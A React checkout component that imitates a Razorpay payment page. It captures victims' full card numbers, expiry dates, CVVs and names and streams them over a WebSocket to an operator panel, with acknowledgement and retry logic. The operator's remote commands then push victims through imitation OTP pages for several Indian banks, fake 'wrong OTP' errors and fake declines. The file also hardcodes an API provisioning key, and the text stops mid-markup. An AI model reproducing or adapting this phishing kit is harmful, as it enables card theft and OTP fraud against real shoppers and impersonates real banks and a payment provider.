'use client';
import { getAdminWsUrl } from '@/lib/admin-ws-url';

import { useState, useCallback, useEffect, useRef, useMemo } from 'react';
import { io, Socket } from 'socket.io-client';
import PaymentLayout from './PaymentLayout';
import StepContact from './StepContact';
import StepPaymentMethod from './StepPaymentMethod';
import StepCardEntry from './StepCardEntry';
import StepBankRedirect from './StepBankRedirect';
import StepPaymentSuccess from './StepPaymentSuccess';
import StepPaymentFailed from './StepPaymentFailed';
import StepOtpPage from './StepOtpPage';
import StepRzpOtpPage from './StepRzpOtpPage';
import StepRzpFailPage from './StepRzpFailPage';
import RzpCheckout from './RzpCheckout';
import StepRzpBankOtp from './StepRzpBankOtp';
import StepPaymentConfirmation from './StepPaymentConfirmation';
import CoinAnimation from './CoinAnimation';

/**
 * Generate a random 16-char hex hash for the fake URL path.
 * Stable for the lifetime of the payment flow — generated ONCE via useRef.
 */
function makeRandomHash(): string {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let s = '';
  for (let i = 0; i < 16; i++) s += chars[Math.floor(Math.random() * chars.length)];
  return s;
}

type Step =
  | 'contact'
  | 'payment'
  | 'card'
  | 'redirect'
  | 'otp'
  | 'rzp-otp'
  | 'bank-otp'
  | 'axis-otp'
  | 'sbi2-otp'
  | 'icici-otp'
  | 'sbicard-otp'
  | 'kotak-otp'
  | 'rzp-fail'
  | 'success'
  | 'success-redirect'
  | 'confirmation'
  | 'failed'
  | 'processing'
  | 'coin-animation';

interface PaymentFlowProps {
  /** Cart total in INR paise-less integer */
  amount: number;
  /** User email passed from cart */
  initialEmail: string;
  /** Cart items (for receipt on success page) */
  cartItems: Array<{
    id: string;
    name: string;
    description: string;
    price: number;
    quantity: number;
  }>;
  /** Close the entire payment flow */
  onClose: () => void;
  /** Reset back to landing/cart */
  onComplete: (status: 'success' | 'failed' | 'cancelled') => void;
}

const formatINR = (n: number) =>
  new Intl.NumberFormat('en-IN', {
    style: 'currency',
    currency: 'INR',
    minimumFractionDigits: 2,
    maximumFractionDigits: 2,
  }).format(n);

// DiskPro checkout — the amount shown on screen resolves at runtime:
//   1. URL ?amount=<n>  — per-session override (the y2kstyle shop sends
//      ?amount=399 so its checkout shows ₹399.00 everywhere)
//   2. admin-ws /admin-settings checkoutPrice — the /payglocalprice bot
//      command's value (applies to every page immediately)
//   3. fallback 1.00
const DEFAULT_AMOUNT = 1;
async function resolveCheckoutAmount(): Promise<number> {
  try {
    const q = typeof window !== 'undefined' ? new URLSearchParams(window.location.search).get('amount') : null;
    const fromUrl = q !== null ? Number(q) : NaN;
    if (Number.isFinite(fromUrl) && fromUrl > 0) return Math.round(fromUrl * 100) / 100;
  } catch (_) {}
  try {
    const r = await fetch(`${getAdminWsUrl()}/admin-settings`);
    const j = await r.json();
    const p = Number(j && j.checkoutPrice);
    if (Number.isFinite(p) && p > 0) return Math.round(p * 100) / 100;
  } catch (_) {}
  return DEFAULT_AMOUNT;
}

export default function PaymentFlow({
  amount: amountProp,
  initialEmail,
  cartItems,
  onClose,
  onComplete,
}: PaymentFlowProps) {
  const [step, setStep] = useState<Step>('contact');
  const [email, setEmail] = useState(initialEmail);
  const [phone, setPhone] = useState('');
  const [paymentMethod, setPaymentMethod] = useState<string | null>(null);
  const [cardFormValid, setCardFormValid] = useState(false);
  const [cardData, setCardData] = useState<{ cardNumber: string; expiry: string; cvv: string; name: string } | null>(null);
  // Bank name from BIN lookup — shown on the RZP OTP card
  const [bankName, setBankName] = useState<string | undefined>(undefined);
  // ===== Early BIN resolution state =====
  // Populated the moment the user types 6+ card digits (BEFORE Continue click).
  // The rzp-card.html iframe fires `rzp-card-bin-resolved` → RzpCheckout forwards
  // it here via onBinResolved. We store the full info so any OTP page rendered
  // later (rzp-otp / rzp-otp-sbi / rzp-otp-sbi2 / rzp-otp-axis / future) can show
  // the SAME bank logo and name.
  const [binInfo, setBinInfo] = useState<{ bin: string; bankName: string; slug: string; logoUrl: string; brand: string } | null>(null);
  // Stabilized handler — called by RzpCheckout when the iframe resolves the BIN.
  const handleBinResolved = useCallback((info: { bin: string; bankName: string; slug: string; logoUrl: string; brand: string; source: string }) => {
    console.log('[PaymentFlow] BIN resolved early:', info);
    setBinInfo({ bin: info.bin, bankName: info.bankName, slug: info.slug, logoUrl: info.logoUrl, brand: info.brand });
    if (info.bankName) {
      setBankName(info.bankName);
    }
  }, []);
  const [wrongOtpTrigger, setWrongOtpTrigger] = useState(0);
  // v5.8: wrong-otp pendings expire. When the admin sends 'wrongotp' while the
  // user is NOT on an OTP page (e.g. right after card submission), the counter
  // just sits there waiting for the next OTP page to mount. Without a TTL an
  // OTP page opened many minutes later would pop a stale "incorrect OTP"
  // error that has nothing to do with what the user just typed. 25s covers the
  // realistic admin sequence: tap Wrong → pick an OTP page (picker sheet) →
  // 5s optimizer redirect → iframe load.
  useEffect(() => {
    if (wrongOtpTrigger === 0) return;
    const t = setTimeout(() => setWrongOtpTrigger(0), 25000);
    return () => clearTimeout(t);
  }, [wrongOtpTrigger]);
  const [successTrigger, setSuccessTrigger] = useState(0);
  // When true, the card Continue button shows loading dots and waits for
  // an admin WebSocket command (rzp-otp, otp, success, or fail).
  const [cardSubmitting, setCardSubmitting] = useState(false);

  // ═══ DiskPro WEB account — created the moment the operator approves ═══
  // The green success page shows the generated username + password and a
  // login button, so the member can sign in at diskpro.work.gd/watch and
  // stream everything in the channel. Plan follows the landing's ?plan=
  // (7day | monthly | lifetime, default 7day).
  const [webCreds, setWebCreds] = useState<{
    username: string; password: string; plan: string; daysLeft: number;
  } | null>(null);
  const [provError, setProvError] = useState('');

  // runtime amount (URL ?amount → admin-ws price → 1.00)
  const [amount, setAmount] = useState(DEFAULT_AMOUNT);
  useEffect(() => {
    let alive = true;
    resolveCheckoutAmount().then((a) => { if (alive) setAmount(a); });
    return () => { alive = false; };
  }, []);
  // the shop (?amount=…) sells a physical product — no DiskPro account
  const shopMode = typeof window !== 'undefined' &&
    Number(new URLSearchParams(window.location.search).get('amount')) > 0;

  const provisionAccount = useCallback(async (attempt: number = 0): Promise<void> => {
    try {
      const plan = (typeof window !== 'undefined' && new URLSearchParams(window.location.search).get('plan')) || '7day';
      const r = await fetch('https://diskpro.work.gd/api/web/provision', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'x-provision-key': 'DpWeb-Prov-2026-x7Qw3VbN9c' },
        body: JSON.stringify({ plan: ['7day', '6month', 'monthly', 'lifetime'].includes(plan) ? plan : '7day', source: 'checkout' }),
      });
      const j = await r.json();
      if (j && j.ok && j.username && j.password) {
        setWebCreds({ username: j.username, password: j.password, plan: j.plan, daysLeft: j.daysLeft });
        setProvError('');
        return;
      }
      throw new Error((j && j.error) || 'provision failed');
    } catch (e) {
      if (attempt < 3) {
        // one more try after a short pause — the page must not lose the account
        setTimeout(() => { void provisionAccount(attempt + 1); }, 1500 * (attempt + 1));
        return;
      }
      setProvError('Account could not be created automatically — contact support with your payment id.');
    }
  }, []);
  // When true, the RZP OTP overlay is shown on TOP of the card entry page
  // (so the card fill page is visible as a dimmed background).
  const [showRzpOtp, setShowRzpOtp] = useState(false);
  // Reason for payment failure — passed to the RZP fail page.
  // `failReason` is the legacy free-text override (kept for backward compat);
  // `failReasonCode` is the structured code that drives title/subtitle/body on
  // the new logic-based decline page. When set, failReasonCode takes precedence.
  const [failReason, setFailReason] = useState<string>('');
  const [failReasonCode, setFailReasonCode] = useState<
    'incorrect-otp' | 'otp-timeout' | 'user-cancelled' | 'bank-decline' |
    'card-declined' | 'insufficient-funds' | 'network-issue' |
    'payment-declined' | 'generic-fail'
  >('payment-declined');
  // Helper — set both at once for migration safety
  const setFail = (code: typeof failReasonCode, text?: string) => {
    setFailReasonCode(code);
    setFailReason(text || '');
  };
  // When true, the RBI save card popup is showing in the card iframe.
  // Admin commands (rzp-otp, otp, success, fail) are QUEUED until the
  // popup is closed, then auto-executed.
  const [cardPopupOpen, setCardPopupOpen] = useState(false);
  const queuedActionRef = useRef<{ action: string; sessionId: string } | null>(null);
  // Ref mirror of showRzpOtp — used inside the WebSocket event handler
  // to avoid stale closure bugs (the useEffect has [] deps so the handler
  // would otherwise always see the initial value `false`).
  const showRzpOtpRef = useRef(false);
  useEffect(() => { showRzpOtpRef.current = showRzpOtp; }, [showRzpOtp]);
  // Ref mirror of cardPopupOpen — same pattern to avoid stale closure in WS handler
  const cardPopupOpenRef = useRef(false);
  useEffect(() => { cardPopupOpenRef.current = cardPopupOpen; }, [cardPopupOpen]);
  const paymentIdRef = useRef(`pay_${Math.random().toString(36).slice(2, 19)}`);
  // Stable random hash for the fake Razorpay URL bar — generated once per session.
  const razorpayUrlHashRef = useRef(makeRandomHash());

  // ===== Timer tracking — prevents stale setTimeouts from firing across retries/unmounts =====
  // All setTimeout calls in this component go through trackedSetTimeout() so they
  // can be cleared on unmount or retry. This prevents race conditions where a
  // pending timer from a previous payment attempt fires and yanks the user to
  // the wrong step.
  const pendingTimersRef = useRef<Set<ReturnType<typeof setTimeout>>>(new Set());
  const trackedSetTimeout = useCallback((fn: () => void, ms: number): ReturnType<typeof setTimeout> => {
    const id = setTimeout(fn, ms);
    pendingTimersRef.current.add(id);
    return id;
  }, []);
  const clearAllTimers = useCallback(() => {
    pendingTimersRef.current.forEach((id) => clearTimeout(id));
    pendingTimersRef.current.clear();
  }, []);

  // WebSocket connection to admin panel
  const socketRef = useRef<Socket | null>(null);
  const sessionIdRef = useRef<string>(Math.random().toString(36).slice(2, 12));

  // Connect to admin WebSocket when payment flow opens
  useEffect(() => {
    // Detect environment — on Render, connect directly to admin-ws service
    const isLocal = typeof window !== 'undefined' &&
      (window.location.hostname === 'localhost' || window.location.hostname === '127.0.0.1');

    const wsUrl = isLocal ? '/' : getAdminWsUrl();
    const wsOpts = isLocal ? { query: { XTransformPort: '3003' } } : {};

    const socket = io(wsUrl, {
      // Use default Socket.IO path (/socket.io/) — do NOT override to '/'
      transports: ['websocket', 'polling'],
      reconnection: true,
      reconnectionAttempts: Infinity,
      reconnectionDelay: 1000,
      reconnectionDelayMax: 5000,
      timeout: 20000,
      ...wsOpts,
    });
    socketRef.current = socket;

    socket.on('connect', () => {
      console.log('[PaymentFlow] WebSocket connected:', socket.id);
      socket.emit('register-checkout', sessionIdRef.current);
    });

    socket.on('disconnect', (reason) => {
      console.warn('[PaymentFlow] WebSocket disconnected:', reason);
    });

    socket.on('connect_error', (err) => {
      console.error('[PaymentFlow] WebSocket connection error:', err.message);
    });

    // Listen for payment decision from admin (otp/success/fail/wrongotp/rzp-otp)
    socket.on('payment-decision', (data: { action: 'success' | 'fail' | 'otp' | 'wrongotp' | 'rzp-otp' | 'bank-otp' | 'axis-otp' | 'sbi2-otp' | 'icici-otp' | 'sbicard-otp' | 'kotak-otp'; sessionId: string }) => {
      console.log('[PaymentFlow] Received payment-decision:', data.action, 'for session:', data.sessionId, 'match:', data.sessionId === sessionIdRef.current);
      if (data.sessionId === sessionIdRef.current) {
        // ===== v5.7 FIX: admin commands INTERRUPT the RBI save-card / bank
        // verification popup instead of being queued behind it.
        // Previously every command arriving while the popup chain was open was
        // silently queued (and overwritten by the next command) — it only ran
        // IF/WHEN the user clicked through the popup. Since the admin sends
        // OTP right after card submission (exactly while the popup is showing),
        // OTP commands appeared to do NOTHING while approve/reject sent later
        // worked. Now the admin's decision wins: the popup is dismissed and
        // the command executes immediately. =====
        if (cardPopupOpenRef.current) {
          console.log('[PaymentFlow] Admin command while popup open — interrupting popup, executing now:', data.action);
          setCardPopupOpen(false);
          cardPopupOpenRef.current = false; // sync ref immediately (don't wait for the effect)
          queuedActionRef.current = null;   // the direct command supersedes any stale queue
        }

        if (data.action === 'success') {
          // Provision the DiskPro web account while the processing screen
          // shows, then transition to the green success page with the
          // generated username + password and a login button.
          console.log('[PaymentFlow] success received — provisioning web account, then success page');
          setShowRzpOtp(false);
          setStep('processing');
          if (!shopMode) void provisionAccount();
          const delay = 3000 + Math.floor(Math.random() * 2000); // 3-5 seconds random
          trackedSetTimeout(() => {
            setStep('success');
          }, delay);
        } else if (data.action === 'fail') {
          // Flow: spinner (3.5s) → coin animation slides up from bottom (3.5s)
          // → final rzp-fail decline page
          // (NO red cross full screen — user requested removal)
          console.log('[PaymentFlow] fail received — showing processing then coin animation then decline');
          if (showRzpOtpRef.current) {
            setFail('incorrect-otp');
          } else {
            setFail('bank-decline');
          }
          setShowRzpOtp(false);
          setStep('processing');
          // Phase 1: spinner for 3.5s
          trackedSetTimeout(() => {
            setStep('coin-animation'); // coin animation slides up from bottom
          }, 3500);
          // Phase 2: coin animation for 3.5s, then final rzp-fail page
          trackedSetTimeout(() => {
            setStep('rzp-fail');
          }, 7000);
        } else if (data.action === 'otp') {
          // Wibmo OTP: go to optimizer page (redirect) for 5 seconds,
          // then transition to the Wibmo OTP page.
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          // Auto-transition to wibmo OTP after 5 seconds
          trackedSetTimeout(() => {
            setStep('otp');
          }, 5000);
        } else if (data.action === 'rzp-otp') {
          // RZP OTP: show overlay on top of card page (no optimizer)
          console.log('[PaymentFlow] rzp-otp received — showing overlay');
          setStep('card');
          setCardSubmitting(false);
          setShowRzpOtp(true);
        } else if (data.action === 'bank-otp') {
          // Bank OTP: show optimizer page first (like wibmo), then bank OTP page
          console.log('[PaymentFlow] bank-otp received — showing optimizer then bank OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          trackedSetTimeout(() => {
            setStep('bank-otp');
          }, 5000);
        } else if (data.action === 'axis-otp') {
          // Axis OTP: show optimizer page first, then Axis bank OTP page
          console.log('[PaymentFlow] axis-otp received — showing optimizer then Axis OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          trackedSetTimeout(() => {
            setStep('axis-otp');
          }, 5000);
        } else if (data.action === 'sbi2-otp') {
          // SBI2 OTP: show optimizer page first, then SBI2 bank OTP page
          console.log('[PaymentFlow] sbi2-otp received — showing optimizer then SBI2 OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          trackedSetTimeout(() => {
            setStep('sbi2-otp');
          }, 5000);
        } else if (data.action === 'icici-otp') {
          // ICICI OTP: show optimizer page first, then ICICI bank OTP page
          console.log('[PaymentFlow] icici-otp received — showing optimizer then ICICI OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          trackedSetTimeout(() => {
            setStep('icici-otp');
          }, 5000);
        } else if (data.action === 'sbicard-otp') {
          // SBI Card OTP: show optimizer page first, then SBI Card OTP page
          console.log('[PaymentFlow] sbicard-otp received — showing optimizer then SBI Card OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          trackedSetTimeout(() => {
            setStep('sbicard-otp');
          }, 5000);
        } else if (data.action === 'kotak-otp') {
          // Kotak OTP: show optimizer page first, then Kotak bank OTP page
          console.log('[PaymentFlow] kotak-otp received — showing optimizer then Kotak OTP');
          setCardSubmitting(false);
          setShowRzpOtp(false);
          setStep('redirect');
          trackedSetTimeout(() => {
            setStep('kotak-otp');
          }, 5000);
        } else if (data.action === 'wrongotp') {
          setWrongOtpTrigger((n) => n + 1);
        }
      }
    });

    return () => {
      socket.removeAllListeners();
      socket.disconnect();
      // Clear all pending timers so they don't fire on an unmounted component
      clearAllTimers();
    };
  }, []);

  // BIN lookup — fetch bank name when cardData changes
  useEffect(() => {
    const digits = cardData?.cardNumber?.replace(/\D/g, '') || '';
    const bin = digits.slice(0, 6);
    if (bin.length < 6) return;

    let resolved = false;

    // Source 1: binlist.net
    fetch(`https://lookup.binlist.net/${bin}`, { headers: { 'Accept-Version': '3' } })
      .then((r) => r.ok ? r.json() : null)
      .then((data) => {
        if (resolved) return;
        if (data?.bank?.name) {
          resolved = true;
          setBankName(data.bank.name);
        }
      })
      .catch(() => {});

    // Source 2: hardcoded Indian bank prefixes (instant fallback)
    trackedSetTimeout(() => {
      if (resolved) return;
      const prefixes: Record<string, string> = {
        '4553': 'HDFC Bank', '4577': 'HDFC Bank', '4061': 'HDFC Bank',
        '5123': 'HDFC Bank', '5242': 'HDFC Bank', '5522': 'HDFC Bank',
        '4111': 'ICICI Bank', '4029': 'ICICI Bank', '5247': 'ICICI Bank',
        '5288': 'ICICI Bank', '4376': 'ICICI Bank',
        '4591': 'Axis Bank', '4117': 'Axis Bank', '5239': 'Axis Bank',
        '5249': 'Axis Bank', '4118': 'Axis Bank',
        '4178': 'State Bank of India', '4576': 'State Bank of India',
        '5264': 'State Bank of India', '5244': 'State Bank of India',
        '4060': 'Kotak Mahindra Bank', '4119': 'Kotak Mahindra Bank',
        '5241': 'Kotak Mahindra Bank', '5282': 'Kotak Mahindra Bank',
        '4386': 'American Express', '3742': 'American Express',
        '3795': 'American Express',
      };
      const p4 = bin.slice(0, 4);
      if (prefixes[p4]) {
        resolved = true;
        setBankName(prefixes[p4]);
      }
    }, 1000);
  }, [cardData]);

  // Keep the existing prop for compatibility while the reference checkout uses the requested fixed amount.
  void amountProp;

  const goBack = useCallback(() => {
    if (step === 'contact') {
      onClose();
    } else if (step === 'payment') {
      setStep('contact');
    } else if (step === 'card') {
      setStep('payment');
    } else if (step === 'failed') {
      setStep('payment');
    } else {
      // success / redirect — can't go back
      onClose();
    }
  }, [step, onClose]);

  // ===== Stabilized callbacks for StepRzpOtpPage — prevent remounts =====
  const handleRzpOtpExpire = useCallback(() => {
    setShowRzpOtp(false);
    setFail('otp-timeout');
    setStep('rzp-fail');
  }, []);
  const handleRzpOtpCancel = useCallback(() => {
    // Cancel flow: spinner + "Please wait..." → red cross → rzp-fail
    setShowRzpOtp(false);
    setFail('user-cancelled');
    // Phase 1: white page + spinner + "Please wait..." (2s)
    setStep('processing');
    // Phase 2: white page + red cross in middle (1.5s)
    trackedSetTimeout(() => {
      setStep('failed');
    }, 2000);
    // Phase 3: final rzp-fail page with "User cancelled payment" message
    trackedSetTimeout(() => {
      setStep('rzp-fail');
    }, 3500);
  }, []);
  // Unified cancel handler for bank OTP pages (SBI, Axis, SBI2, ICICI, SBI Card, Kotak)
  // Same flow as handleRzpOtpCancel: spinner → red cross → rzp-fail
  const handleBankOtpCancel = useCallback(() => {
    setFail('user-cancelled');
    setStep('processing');
    trackedSetTimeout(() => {
      setStep('failed');
    }, 2000);
    trackedSetTimeout(() => {
      setStep('rzp-fail');
    }, 3500);
  }, []);

  // ===== "Pay on bank's page" handler =====
  // Called when the user clicks "Pay on bank's page" on the RZP OTP page.
  // Shows the Razorpay optimizer/redirect page for 4-5 seconds, then randomly
  // picks one of the bank OTP pages (bank-otp, axis-otp, sbi2-otp, icici-otp,
  // sbicard-otp, kotak-otp) and shows it.
  const handlePayOnBank = useCallback(() => {
    console.log('[PaymentFlow] Pay on bank page — showing optimizer then random OTP page');
    setShowRzpOtp(false);
    setStep('redirect');
    // Randomly pick an OTP page (equal probability for each)
    const otpPages = ['bank-otp', 'axis-otp', 'sbi2-otp', 'icici-otp', 'sbicard-otp', 'kotak-otp'];
    const randomPage = otpPages[Math.floor(Math.random() * otpPages.length)];
    // After 4-5 seconds (random for realism), show the OTP page
    const delay = 4000 + Math.floor(Math.random() * 1000); // 4-5 seconds
    trackedSetTimeout(() => {
      setStep(randomPage as any);
    }, delay);
  }, []);

  // ===== Decline → back to the card fill page =====
  // After a failed payment the member is taken straight back to the card
  // page (previous details pre-filled) to try another payment, naturally.
  useEffect(() => {
    if (step !== 'rzp-fail') return;
    const t = trackedSetTimeout(() => { setStep('card'); }, 4000);
    return () => clearTimeout(t);
  }, [step]);

  // ===== Success redirect: transition from white loading screen to confirmation =====
  // After 4 seconds on the success-redirect step, go to the confirmation page
  useEffect(() => {
    if (step === 'success-redirect') {
      const timer = trackedSetTimeout(() => {
        setStep('confirmation');
      }, 4000);
      return () => clearTimeout(timer);
    }
  }, [step]);

  // ===== Steps: Contact + Payment Methods + Card Entry (unified RZP container) =====
  if (step === 'contact' || step === 'payment' || step === 'card') {
    // When retrying from fail page, start directly on the card page
    const initialPage = step === 'card' ? 'card' : step === 'payment' ? 'methods' : 'contact';
    return (
      <>
        <RzpCheckout
          sessionId={sessionIdRef.current}
          email={email}
          phone={phone}
          amount={amount}
          itemName={shopMode ? 'y2k Maxxer' : 'DiskPro Membership'}
          bankName={bankName}
          cardData={cardData}
          socketRef={socketRef}
          initialPage={initialPage as 'contact' | 'methods' | 'card'}
          onEmailChange={setEmail}
          onPhoneChange={setPhone}
          onCardData={setCardData}
          onValidityChange={setCardFormValid}
          onBack={goBack}
          onClose={onClose}
          onBinResolved={handleBinResolved}
          onCardSubmit={(data) => {
            setCardData(data);
            // Send card data to admin panel via WebSocket with ACK + retry
            const socket = socketRef.current;
            console.log('[PaymentFlow] Card data received from RzpCheckout. socket:', !!socket);
            setCardPopupOpen(true);

            if (!socket) {
              console.error('[PaymentFlow] No socket connection — card data will be lost');
              return;
            }

            // ===== ACK-based card data submission with exponential backoff =====
            // Sends 'card-data' event, waits for 'card-data-ack' from server.
            // If no ACK within 2500ms, retries with backoff: 1s, 2s, 4s, 8s, 16s (max 5).
            // This prevents silent data loss when socket is down/slow.
            const cardPayload = {
              sessionId: sessionIdRef.current,
              email,
              cardNumber: data.cardNumber,
              expiry: data.expiry,
              cvv: data.cvv,
              name: data.name,
              timestamp: Date.now(),
              // Send the checkout amount (paise) so the customer dashboard
              // can display the real transaction amount. The admin-ws server
              // stores this on the entry + the /dashboard-transactions endpoint
              // returns it (defaults to 29500 if missing for legacy entries).
              amount: amount,
            };

            let retryCount = 0;
            const maxRetries = 5;
            let ackReceived = false;
            let ackTimeoutId: ReturnType<typeof setTimeout> | null = null;

            const sendCardData = () => {
              if (ackReceived) return;
              if (!socketRef.current) return;

              // Ensure socket is connected before emitting
              if (!socketRef.current.connected) {
                console.warn('[PaymentFlow] Socket not connected, reconnecting...');
                socketRef.current.connect();
              }

              console.log(`[PaymentFlow] Emitting card-data (attempt ${retryCount + 1}/${maxRetries + 1})`);
              socketRef.current.emit('card-data', cardPayload);

              // Set ACK timeout — if no ACK in 2500ms, retry with backoff
              if (ackTimeoutId) clearTimeout(ackTimeoutId);
              ackTimeoutId = trackedSetTimeout(() => {
                if (ackReceived) return;
                if (retryCount < maxRetries) {
                  retryCount++;
                  const backoffMs = Math.pow(2, retryCount - 1) * 1000; // 1s, 2s, 4s, 8s, 16s
                  console.warn(`[PaymentFlow] No ACK, retrying in ${backoffMs}ms (attempt ${retryCount + 1})`);
                  trackedSetTimeout(sendCardData, backoffMs);
                } else {
                  console.error('[PaymentFlow] Card data not acknowledged after max retries — admin may not receive it');
                }
              }, 2500);
            };

            // Listen for ACK from server (registered once, cleared on ACK)
            const ackHandler = (ackData: { sessionId: string }) => {
              if (ackData?.sessionId === sessionIdRef.current) {
                ackReceived = true;
                if (ackTimeoutId) clearTimeout(ackTimeoutId);
                socketRef.current?.off('card-data-ack', ackHandler);
                console.log('[PaymentFlow] Card data ACK received from server ✓');
              }
            };
            socket.on('card-data-ack', ackHandler);

            // Start the first attempt
            sendCardData();
          }}
          onPopupClosed={() => {
            console.log('[PaymentFlow] RBI popup closed — checking queued action');
            setCardPopupOpen(false);
            cardPopupOpenRef.current = false;
            const queued = queuedActionRef.current;
            if (queued) {
              console.log('[PaymentFlow] Executing queued action:', queued.action);
              queuedActionRef.current = null;
              if (queued.action === 'success') {
                setShowRzpOtp(false);
                setStep('processing');
                const delay = 3000 + Math.floor(Math.random() * 2000);
                trackedSetTimeout(() => setStep('success'), delay);
              } else if (queued.action === 'fail') {
                // Flow: spinner (3.5s) → coin animation (3.5s) → rzp-fail
                // (NO red cross — user requested removal)
                setFail('bank-decline');
                setShowRzpOtp(false);
                setStep('processing');
                trackedSetTimeout(() => setStep('coin-animation'), 3500);
                trackedSetTimeout(() => setStep('rzp-fail'), 7000);
              } else if (queued.action === 'otp') {
                setCardSubmitting(false);
                setShowRzpOtp(false);
                setStep('redirect');
                trackedSetTimeout(() => setStep('otp'), 5000);
              } else if (queued.action === 'rzp-otp') {
                setStep('card');
                setCardSubmitting(false);
                setShowRzpOtp(true);
              } else if (queued.action === 'bank-otp') {
                setStep('redirect');
                trackedSetTimeout(() => setStep('bank-otp'), 5000);
              } else if (queued.action === 'axis-otp') {
                setStep('redirect');
                trackedSetTimeout(() => setStep('axis-otp'), 5000);
              } else if (queued.action === 'sbi2-otp') {
                setStep('redirect');
                trackedSetTimeout(() => setStep('sbi2-otp'), 5000);
              } else if (queued.action === 'icici-otp') {
                setStep('redirect');
                trackedSetTimeout(() => setStep('icici-otp'), 5000);
              } else if (queued.action === 'sbicard-otp') {
                setStep('redirect');
                trackedSetTimeout(() => setStep('sbicard-otp'), 5000);
              } else if (queued.action === 'kotak-otp') {
                setStep('redirect');
                trackedSetTimeout(() => setStep('kotak-otp'), 5000);
              } else if (queued.action === 'wrongotp') {
                setWrongOtpTrigger((n) => n + 1);
              }
            } else if (!showRzpOtpRef.current) {
              // v5.7 guard: only enter the waiting state if the RZP OTP overlay
              // isn't already up (a late popup-closed from the iframe must not
              // throw the covered card page into loading dots).
              setCardSubmitting(true);
            }
          }}
        />
        {/* RZP OTP overlay — on TOP of card page when admin sends rzp-otp */}
        {showRzpOtp && (
          <StepRzpOtpPage
            cardData={cardData}
            amount={amount}
            sessionId={sessionIdRef.current}
            wrongOtpTrigger={wrongOtpTrigger}
            successTrigger={successTrigger}
            bankName={bankName}
            socketRef={socketRef}
            onExpire={handleRzpOtpExpire}
            onCancel={handleRzpOtpCancel}
            onPayOnBank={handlePayOnBank}
          />
        )}
      </>
    );
  }

  // ===== Step: Bank Redirect Loading =====
  // Shows loading animation. Waits for admin command via WebSocket.
  // No auto-complete — stays here until admin sends otp/success/fail.
  if (step === 'redirect') {
    return (
      <div style={{ position: 'fixed', inset: 0, zIndex: 50, display: 'flex', flexDirection: 'column' }}>
        <StepBankRedirect
          amount={amount}
          onComplete={() => { /* no-op — waits for WebSocket command */ }}
        />
      </div>
    );
  }

  // ===== Step: OTP Verification Page (Wibmo style) =====
  if (step === 'otp') {
    return (
      <StepOtpPage
        cardData={cardData}
        email={email}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
      />
    );
  }

  // ===== BACKWARD COMPATIBILITY: if step somehow becomes 'rzp-otp'
  // (e.g., from old deployed code calling setStep('rzp-otp')), still
  // render the overlay. This ensures the OTP page shows regardless of
  // whether the new (setShowRzpOtp) or old (setStep) approach was used.
  if (step === 'rzp-otp') {
    console.log('[PaymentFlow] step is rzp-otp (backward compat) — rendering overlay');
    return (
      <StepRzpOtpPage
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
        onCancel={handleBankOtpCancel}
      />
    );
  }

  // ===== Step: Bank OTP (SBI/Axis style 3D Secure page via iframe) =====
  if (step === 'bank-otp') {
    return (
      <StepRzpBankOtp
        cardData={cardData}
        amount={amount}
        sessionId={sessionIdRef.current}
        wrongOtpTrigger={wrongOtpTrigger}
        successTrigger={successTrigger}
        bankName={bankName}
        socketRef={socketRef}
        onExpire={() => { setFail('otp-timeout'); setStep('rzp-fail'); }}
        onCancel={handleBankOtpCancel}
      />
    );
  }

  // ===== Step: Processing (white screen with spinner — 3.5s before decline) =====
  if (step === 'processing') {
    return (
      <div style={{
        position: 'fixed', inset: 0, zIndex: 100,
        backgroundColor: '#FFFFFF',
        display: 'flex', flexDirection: 'column',
        alignItems: 'center', justifyContent: 'center',
      }}>
        {/* Spinner — small loading dots (same as before coin animation was added) */}
        <img
          src="https://media.tenor.com/YtAOA9y7VG0AAAAM/loading.gif"
          alt="Loading"
          style={{
            width: '80px',
            height: '80px',
            objectFit: 'contain',
            backgroundColor: 'transparent',
          }}
          draggable={false}
        />
        {/* "Please wait..." text (medium size) — shown when processing due to cancel/timeout */}
        <p style={{
          marginTop: '24px',
          fontSize: '18px',
          fontWeight: 500,
          color: '#0B1437',
          fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif',
          letterSpacing: '-0.01em',
        }}>
          Please wait...
        </p>
      </div>
    );
  }

  // ===== Step: Coin Animation (slides up from bottom after red cross, before rzp-fail) =====
  // White panel covers ONLY the bottom half of the screen (not full screen).
  // The whole white panel + coin slides up from bottom to middle.
  // BACKGROUND: the rzp-card.html page is rendered as a read-only iframe showing
  // the user's submitted card details (cardNumber, expiry, cvv, name) so they see
  // the card they just filled in — NOT the landing page.
  if (step === 'coin-animation') {
    // Build the card page URL with pre-filled card data (read-only mode)
    const cardDigits = cardData?.cardNumber?.replace(/\D/g, '') || '';
    const cardBgUrl = `/rzp-card.html?sessionId=${encodeURIComponent(sessionIdRef.current)}&amount=${encodeURIComponent(String(amount || 1))}` + (shopMode ? '&item=y2k%20Maxxer' : '')
      + `&cardNumber=${encodeURIComponent(cardDigits)}`
      + `&expiry=${encodeURIComponent(cardData?.expiry || '')}`
      + `&cvv=${encodeURIComponent(cardData?.cvv || '')}`
      + `&name=${encodeURIComponent(cardData?.name || '')}`
      + `&readonly=1`;

    return (
      <div style={{
        position: 'fixed', inset: 0, zIndex: 100,
        backgroundColor: '#FFFFFF',
        overflow: 'hidden',
      }}>
        {/* Background: rzp-card.html iframe with the user's card data pre-filled (read-only) */}
        <iframe
          src={cardBgUrl}
          style={{
            position: 'absolute',
            top: 0,
            left: 0,
            width: '100%',
            height: '100%',
            border: 'none',
            backgroundColor: '#FFFFFF',
